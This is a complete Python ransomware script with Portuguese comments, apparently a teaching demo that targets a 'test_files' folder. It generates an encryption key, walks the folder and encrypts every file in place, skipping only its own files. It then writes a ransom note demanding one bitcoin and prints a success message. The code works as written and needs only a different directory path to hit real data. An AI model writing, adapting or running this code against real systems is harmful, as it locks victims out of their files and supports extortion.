from cryptography.fernet import Fernet
import os


# 1. Gerar uma chave de criptografia e salvar
def gerar_chave():
    chave = Fernet.generate_key()
    with open("chave.key", "wb") as chave_file:
        chave_file.write(chave)


# 2. Carregar a chave salva
def carregar_chave():
    with open("chave.key", "rb") as chave_file:
        return chave_file.read()


# 3. Criptografar um único arquivo
def criptografar_arquivo(arquivo, chave):
    f = Fernet(chave)
    with open(arquivo, "rb") as file:
        dados = file.read()
    dados_encriptados = f.encrypt(dados)
    with open(arquivo, "wb") as file:
        file.write(dados_encriptados)


# 4. Encontrar arquivos para criptografar
def encontrar_arquivos(diretorio):
    lista = []
    arquivos_ignorados = {"ransomware.py", "descriptografar.py", "LEIA ISSO.txt"}
    for raiz, _, arquivos in os.walk(diretorio):
        for nome in arquivos:
            caminho = os.path.join(raiz, nome)
            if nome not in arquivos_ignorados and not nome.endswith(".key"):
                lista.append(caminho)
    return lista


# 5. Criar mensagem de resgate
def criar_mensagem_resgate():
    with open("LEIA ISSO.txt", "w", encoding="utf-8") as f:
        f.write("Seus arquivos foram criptografados!\n")
        f.write("Envie 1 bitcoin para o endereço X e envie um comprovante!\n")
        f.write("Depois disso, enviaremos a chave para você recuperar seus dados.\n")


# 6. Execução principal
def main():
    gerar_chave()
    chave = carregar_chave()
    arquivos = encontrar_arquivos("test_files")
    for arquivo in arquivos:
        criptografar_arquivo(arquivo, chave)
    criar_mensagem_resgate()
    print("Ransomware executado! Arquivos criptografados!")


if __name__ == "__main__":
    main()
